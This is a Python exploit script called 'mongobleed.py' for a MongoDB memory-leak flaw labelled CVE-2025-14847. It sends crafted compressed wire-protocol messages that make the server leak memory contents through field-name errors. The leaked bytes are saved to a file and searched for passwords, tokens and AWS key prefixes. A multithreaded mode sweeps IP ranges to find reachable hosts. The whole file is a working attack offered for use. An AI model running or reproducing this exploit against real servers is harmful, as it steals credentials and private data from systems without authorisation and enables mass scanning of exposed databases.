#!/usr/bin/env python3
"""
mongobleed.py - CVE-2025-14847 MongoDB Memory Leak Exploit

Original Author: Joe Desimone - x.com/dez_
Modified by: SirBugs (Fares Walid) - Added multithreading & enhanced features
Modified by: ultramax - Added IP range scanning

Exploits zlib decompression bug to leak server memory via BSON field names.
"""

import socket
import struct
import zlib
import re
import argparse
import sys
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
import threading
import ipaddress

def send_probe(host, port, doc_len, buffer_size):
    content = b'\x10a\x00\x01\x00\x00\x00'
    bson = struct.pack('<i', doc_len) + content
    
    op_msg = struct.pack('<I', 0) + b'\x00' + bson
    compressed = zlib.compress(op_msg)
    
    payload = struct.pack('<I', 2013)
    payload += struct.pack('<i', buffer_size)
    payload += struct.pack('B', 2)
    payload += compressed
    
    header = struct.pack('<IIII', 16 + len(payload), 1, 0, 2012)
    
    sock = None
    try:
        sock = socket.socket()
        sock.settimeout(3)
        sock.connect((host, port))
        sock.sendall(header + payload)
        
        response = b''
        start_time = time.time()
        while len(response) < 4 or len(response) < struct.unpack('<I', response[:4])[0]:
            if time.time() - start_time > 3:
                break
            chunk = sock.recv(4096)
            if not chunk:
                break
            response += chunk
        return response
    except:
        return b''
    finally:
        if sock:
            try:
                sock.close()
            except:
                pass

def extract_leaks(response):
    if len(response) < 25:
        return []
    
    try:
        msg_len = struct.unpack('<I', response[:4])[0]
        if struct.unpack('<I', response[12:16])[0] == 2012:
            raw = zlib.decompress(response[25:msg_len])
        else:
            raw = response[16:msg_len]
    except:
        return []
    
    leaks = []
    
    for match in re.finditer(rb"field name '([^']*)'", raw):
        data = match.group(1)
        if data and data not in [b'?', b'a', b'$db', b'ping']:
            leaks.append(data)
    
    for match in re.finditer(rb"type (\d+)", raw):
        leaks.append(bytes([int(match.group(1)) & 0xFF]))
    
    return leaks

def ip_range(start_ip, end_ip):
    start = ipaddress.IPv4Address(start_ip)
    end = ipaddress.IPv4Address(end_ip)
    
    if start > end:
        start, end = end, start
    
    ips = []
    current = start
    while current <= end:
        ips.append(str(current))
        current += 1
    
    return ips

def test_host_connection(host, port):
    try:
        response = send_probe(host, port, 20, 520)
        return response is not None and len(response) > 0
    except:
        return False

def main():
    parser = argparse.ArgumentParser(description='CVE-2025-14847 MongoDB Memory Leak')
    parser.add_argument('--host', default='localhost', help='Target host')
    parser.add_argument('--port', type=int, default=27017, help='Target port')
    parser.add_argument('--host_start', help='Start IP address for range scanning')
    parser.add_argument('--host_end', help='End IP address for range scanning')
    parser.add_argument('--min-offset', type=int, default=20, help='Min doc length')
    parser.add_argument('--max-offset', type=int, default=8192, help='Max doc length')
    parser.add_argument('--output', default='leaked.bin', help='Output file')
    parser.add_argument('--threads', '-t', type=int, default=10, help='Number of threads')
    args = parser.parse_args()
    
    print(f"[*] mongobleed - CVE-2025-14847 MongoDB Memory Leak")
    print(f"[*] Original Author: Joe Desimone - x.com/dez_")
    print(f"[*] Modified by: SirBugs (Fares Walid) - Added multithreading & enhanced features")
    print(f"[*] Modified by: ultramax - Added IP range scanning")

    if args.host_start and args.host_end:
        print(f"[*] IP Range Scanning Mode")
        print(f"[*] Range: {args.host_start} - {args.host_end}")
        print(f"[*] Port: {args.port}")
        print(f"[*] Using {args.threads} threads")
        print()
        
        try:
            ip_list = ip_range(args.host_start, args.host_end)
            print(f"[*] Generated {len(ip_list)} IP addresses to test")
            print()
            
            accessible_hosts = []
            inaccessible_hosts = []
            progress_lock = threading.Lock()
            completed = [0]
            total_ips = len(ip_list)
            
            def test_worker(ip):
                is_accessible = test_host_connection(ip, args.port)
                with progress_lock:
                    completed[0] += 1
                    if is_accessible:
                        accessible_hosts.append(ip)
                        print(f"[+] {ip}:{args.port} - ACCESSIBLE")
                    else:
                        inaccessible_hosts.append(ip)
                    progress = (completed[0] / total_ips) * 100
                    sys.stdout.write(f"\r[*] Progress: {progress:.1f}% ({completed[0]}/{total_ips}) - Accessible: {len(accessible_hosts)}, Inaccessible: {len(inaccessible_hosts)}  ")
                    sys.stdout.flush()
                return ip, is_accessible
            
            with ThreadPoolExecutor(max_workers=args.threads) as executor:
                futures = {executor.submit(test_worker, ip): ip for ip in ip_list}
                for future in as_completed(futures):
                    future.result()
            
            sys.stdout.write('\n\n')
            print("=" * 60)
            print(f"[*] Scan Results:")
            print(f"[*] Total IPs tested: {total_ips}")
            print(f"[*] Accessible: {len(accessible_hosts)}")
            print(f"[*] Inaccessible: {len(inaccessible_hosts)}")
            print()
            
            if accessible_hosts:
                print("[+] ACCESSIBLE HOSTS:")
                for ip in accessible_hosts:
                    print(f"    {ip}:{args.port}")
                print()
            
            return
        except ValueError as e:
            print(f"[!] Invalid IP address format: {e}")
            return
        except Exception as e:
            print(f"[!] Error during IP range scanning: {e}")
            return
    
    # Single host mode
    print(f"[*] Target: {args.host}:{args.port}")
    print(f"[*] Scanning offsets {args.min_offset}-{args.max_offset}")
    print(f"[*] Using {args.threads} threads")
    print()
    
    all_leaked = bytearray()
    unique_leaks = set()
    total_scans = args.max_offset - args.min_offset
    progress_lock = threading.Lock()
    completed = [0]
    
    print(f"[*] Testing connection to {args.host}:{args.port}...")
    test_response = send_probe(args.host, args.port, 20, 520)
    if not test_response:
        print(f"\n[!] Failed to connect or no response from server.")
        return
    print(f"OK (received {len(test_response)} bytes)")
    print()
    
    def probe_worker(doc_len):
        response = send_probe(args.host, args.port, doc_len, doc_len + 500)
        leaks = extract_leaks(response)
        return doc_len, leaks
    
    with ThreadPoolExecutor(max_workers=args.threads) as executor:
        futures = {executor.submit(probe_worker, doc_len): doc_len 
                   for doc_len in range(args.min_offset, args.max_offset)}
        
        for future in as_completed(futures):
            doc_len, leaks = future.result()
            
            with progress_lock:
                completed[0] += 1
                
                for data in leaks:
                    if data not in unique_leaks:
                        unique_leaks.add(data)
                        all_leaked.extend(data)
                        
                        if len(data) > 10:
                            sys.stdout.write('\r' + ' ' * 100 + '\r')
                            preview = data[:80].decode('utf-8', errors='replace')
                            print(f"[+] offset={doc_len:4d} len={len(data):4d}: {preview}")
                
                progress = (completed[0] / total_scans) * 100
                sys.stdout.write(f"\r[*] Progress: {progress:.1f}% ({completed[0]}/{total_scans}) - Leaks: {len(unique_leaks)} ({len(all_leaked)} bytes)  ")
                sys.stdout.flush()
    
    sys.stdout.write('\n')
    
    with open(args.output, 'wb') as f:
        f.write(all_leaked)
    
    print()
    print(f"[*] Total leaked: {len(all_leaked)} bytes")
    print(f"[*] Unique fragments: {len(unique_leaks)}")
    print(f"[*] Saved to: {args.output}")
    
    secrets = [b'login', b'password', b'pass', b'secret', b'key', b'token', b'admin', b'AKIA']
    for s in secrets:
        if s.lower() in all_leaked.lower():
            print(f"[!] Found pattern: {s.decode()}")

if __name__ == '__main__':
    main()
